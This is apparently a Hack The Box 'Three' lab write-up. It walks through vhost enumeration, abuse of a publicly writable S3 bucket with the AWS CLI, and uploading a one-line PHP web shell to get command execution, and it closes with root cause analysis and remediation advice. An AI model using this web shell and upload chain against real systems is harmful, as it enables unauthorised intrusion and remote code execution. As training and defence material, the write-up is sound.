**Platform:** Hack The Box — Starting Point (Tier 1)
**Difficulty:** Very Easy
**Category:** Cloud Misconfiguration (AWS S3) / Web Shell Upload
**Tags:** `Linux` `Virtual Hosts` `AWS S3` `awscli` `PHP Webshell` `Remote Code Execution`

---

## Overview

Three is a Starting Point machine centered on a misconfigured, publicly-writable AWS S3 bucket that backs a live website. The chain involves discovering a virtual host (vhost) hosting an S3-compatible storage endpoint, interacting with it via the AWS CLI, and abusing write access to the bucket to upload a PHP web shell directly into the live website's document root — resulting in remote code execution on the underlying server.

## Methodology

### 1. Reconnaissance

- Connected to the HTB VPN and confirmed connectivity to the target with a ping.

!image.png

!image.png

- Ran an Nmap scan to enumerate open ports and services:
    
    ```bash
    sudo nmap -sC -sV 10.129.173.71     
    [sudo] password for kali: 
    Starting Nmap 7.99 ( https://nmap.org ) at 2026-07-08 10:07 -0400
    Nmap scan report for 10.129.173.71
    Host is up (0.23s latency).
    Not shown: 998 closed tcp ports (reset)
    PORT   STATE SERVICE VERSION
    22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
    | ssh-hostkey: 
    |   2048 17:8b:d4:25:45:2a:20:b8:79:f8:e2:58:d7:8e:79:f4 (RSA)
    |   256 e6:0f:1a:f6:32:8a:40:ef:2d:a7:3b:22:d1:c7:14:fa (ECDSA)
    |_  256 2d:e1:87:41:75:f3:91:54:41:16:b7:2b:80:c6:8f:05 (ED25519)
    80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
    |_http-server-header: Apache/2.4.29 (Ubuntu)
    |_http-title: The Toppers
    Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
    
    Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
    Nmap done: 1 IP address (1 host up) scanned in 19.22 seconds
    
    ```
    
- Identified an HTTP service on port 80.

### 2. Web Enumeration

- Browsed to the target's IP and found a website for a band, with no obvious hostname referenced on the page itself.
- Reviewed the site's "Contact" section and identified an email address referencing a `.htb` domain, revealing the site's actual hostname.

!image.png

- Added the discovered hostname to the local hosts file (`/etc/hosts`) to resolve it to the target IP.

```bash
 sudo nano /etc/hosts 
 
127.0.0.1       localhost
127.0.1.1       kali
::1             localhost ip6-localhost ip6-loopback
ff02::1         ip6-allnodes
ff02::2         ip6-allrouters

10.129.147.74   thetoppers.htb
10.129.147.74   s3.thetoppers.htb
10.129.172.181 unika.htb
10.129.173.71  thetoppers.htb
```

### 3. Virtual Host Discovery

- Recognized that, without a DNS server, subdomain fuzzing against the IP directly would not work, since the server relies on the `Host` header to determine which site to serve (virtual hosting).
- Used Gobuster's `vhost` mode against the discovered hostname to fuzz for additional virtual hosts:
    
    ```bash
    gobuster vhost -u http://thetoppers.htb/ -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain
    ===============================================================
    Gobuster v3.8.2
    by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
    ===============================================================
    [+] Url:                       http://thetoppers.htb/
    [+] Method:                    GET
    [+] Threads:                   10
    [+] Wordlist:                  /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
    [+] User Agent:                gobuster/3.8.2
    [+] Timeout:                   10s
    [+] Append Domain:             true
    [+] Exclude Hostname Length:   false
    ===============================================================
    Starting gobuster in VHOST enumeration mode
    ===============================================================
    s3.thetoppers.htb Status: 404 [Size: 21]
    gc._msdcs.thetoppers.htb Status: 400 [Size: 306]
    Progress: 4989 / 4989 (100.00%)
    ===============================================================
    Finished
    ===============================================================
    
    ```
    

!image.png

- Identified an interesting response that stood out once default/duplicate responses were filtered out (e.g., by response size or by explicitly matching all status codes), revealing a subdomain associated with a storage service.
- Added the newly discovered subdomain to the hosts file as well.

```bash
s3.thetoppers.htb
```

### 4. Service Identification

- Visited the discovered subdomain in a browser and observed output/error text indicative of an Amazon S3-compatible storage service.

!image.png

- Confirmed via research that the response format matched the Amazon S3 API, indicating the service was S3 (or an S3-compatible implementation) rather than a standard web app.

```
The subdomain s3.thetoppers.htb is an Amazon S3 storage bucket associated with the Hack 
The Box (HTB) Starting Point machine Three. To access it, you must add an entry to your 
local /etc/hosts file mapping the target IP to s3.thetoppers.htb, as the machine does 
not use a public DNS server.
```

```
Accessing this subdomain reveals a status = running message, confirming the service is 
active.  It is used to store files for the main website (thetoppers.htb), and attackers 
interact with it using the AWS CLI (awscli) via the --endpoint-url http://s3.thetoppers.htb flag.  This interaction allows for listing 
bucket contents and uploading malicious files, such as a PHP reverse shell, to gain initial access to the system.
```

### 5. Interacting with the Service — AWS CLI

- Installed the AWS CLI locally to interact with the identified S3 endpoint.

```bash
sudo apt install awscli 
awscli is already the newest version (2.31.35-1).
The following packages were automatically installed and are no longer required:
  enchant-2        libmbedx509-7    libsimdutf31         node-cjs-module-lexer
  libabsl20240722  libopenjph0.26   libsodium23          openjdk-21-jre
  libavc1394-0     libopenjph0.27   libstd-rust-1.92     openjdk-21-jre-headless
  libbabeltrace1   libpostal-data   libstd-rust-1.94     python3-pluginbase
  libgdal38        libpostal1       libteamdctl0         python3-tz
  libllhttp9.3     libraw23t64      libunibreak6
  libmbedcrypto16  libsdl2-classic  libxmlsec1-1
  libmbedtls21     libsimdjson30    libxmlsec1-openssl1
Use 'sudo apt autoremove' to remove them.

Summary:
  Upgrading: 0, Installing: 0, Removing: 0, Not Upgrading: 6
```

- Ran the configuration command to set up (placeholder/dummy) credentials, since the service did not require valid AWS account credentials to interact with:
    
    ```bash
    aws configure
    AWS Access Key ID [****************a]: a
    AWS Secret Access Key [****************a]: a
    Default region name [a]: a
    Default output format [a]: a
    ```
    
- Listed available buckets and bucket contents against the custom endpoint:
    
    ```bash
    aws s3 ls --endpoint-url=http://s3.thetoppers.htb s3://thetoppers.htb
                               PRE images/
    2026-07-08 09:35:24          0 .htaccess
    2026-07-08 09:35:25      11952 index.php
    
    ```
    

!image.png

- Found that the bucket directly mirrored the live website's files (including an `index.php`), confirming the bucket was being used as the origin/document root for the public site, and that the server executed PHP.

```bash
aws s3 ls --endpoint-url=http://s3.thetoppers
.htb s3://thetoppers.htb
                           PRE images/
2026-07-08 09:35:24          0 .htaccess
2026-07-08 09:35:25      11952 index.php

```

### 6. Exploitation — Web Shell Upload

- Created a minimal PHP web shell locally (a single-parameter command-execution script).

```bash
nano shell.php 
GNU nano 9.0                             shell.php                                      
<?php system($_GET['cmd']); ?>
```

```bash
cat shell.php
<?php system($_GET['cmd']); ?>
```

- Uploaded the shell directly into the bucket using the AWS CLI's `cp` functionality:
    
    ```bash
    aws --endpoint=http://s3.thetoppers.htb s3 cp shell.php s3://thetoppers.htb
    upload: ./shell.php to s3://thetoppers.htb/shell.php 
    ```
    

```bash
aws s3 ls --endpoint=http://s3.thetoppers.htb 
s3://thetoppers.htb
                           PRE images/
2026-07-08 09:35:24          0 .htaccess
2026-07-08 09:35:25      11952 index.php
2026-07-08 11:05:37         31 shell.php

```

!image.png

- Since the bucket contents were served live by the website, the uploaded file immediately became accessible over HTTP.

### 7. Gaining Code Execution

- Browsed to the uploaded shell on the main site and confirmed command execution by observing output from the supplied command.

```bash
http://10.129.173.71/shell.php?cmd=ls
```

!image.png

- Used the shell to explore the filesystem and locate the flag, either by chaining further commands through the URL parameter or by escalating to a reverse shell for a more interactive session.

### 8. Post-Exploitation

- Enumerated the filesystem via the web shell / reverse shell to locate and retrieve the flag, confirming full completion of the lab.

```bash
http://10.129.173.71/shell.php?cmd=ls+../../../
```

!image.png

```bash
http://10.129.173.71/shell.php?cmd=ls+images
```

!image.png

```bash
http://10.129.173.71/shell.php?cmd=ls+../
```

!image.png

```bash
http://10.129.173.71/shell.php?cmd=cat+../flag.txt
```

!image.png

!image.png

## Root Cause

- **Publicly writable cloud storage:** the S3 bucket backing the production website accepted unauthenticated (or trivially/dummy-authenticated) write operations, allowing any client with the AWS CLI to upload arbitrary files.
- **No separation between storage and execution trust boundaries:** because the same bucket that served static site content also backed a PHP-executing web root, uploading a file was equivalent to achieving remote code execution — there was no validation of uploaded file types or content.
- **Information disclosure via vhost/DNS misconfiguration:** the storage subdomain was discoverable through simple virtual host enumeration, with no additional network-level restriction hiding it from public access.

## Impact

Because the storage backend for the live website was writable without proper authentication or access controls, an attacker was able to go from zero access to full remote code execution on the underlying server with only a handful of CLI commands — no application-layer vulnerability (like an upload form flaw) was even required.

## Recommendations

- **Enforce authentication and least-privilege IAM policies** on all S3 (or S3-compatible) buckets; never allow anonymous/unauthenticated write access to a bucket, especially one backing production content.
- **Separate storage from execution:** avoid serving buckets directly as a PHP-executing web root. If dynamic content is required, proxy/validate content through an application layer rather than allowing direct bucket-to-webroot mirroring.
- **Restrict or firewall internal/management subdomains** (such as storage endpoints) so they are not publicly enumerable or reachable in the same way as the main site.
- **Validate uploaded content types** at the storage layer, and disable script execution for any directory that accepts user- or automation-driven uploads.
- **Monitor bucket access logs** for unexpected write operations or uploads of executable file types.

## Tools Used

- Nmap — service enumeration
- Gobuster (`vhost` mode) — virtual host discovery
- AWS CLI (`awscli`) — S3 bucket enumeration and file upload
- Web browser — service fingerprinting and shell triggering
- PHP web shell — remote code execution

## Conclusion

Three is a practical introduction to cloud storage misconfigurations, showing how a permissive, publicly-writable S3 bucket serving as a website's origin can be turned into full remote code execution with nothing more than the standard AWS CLI. It highlights the importance of applying the same rigor to cloud storage access controls as to any other externally-facing service, and of never conflating "static content storage" with "trusted execution environment."
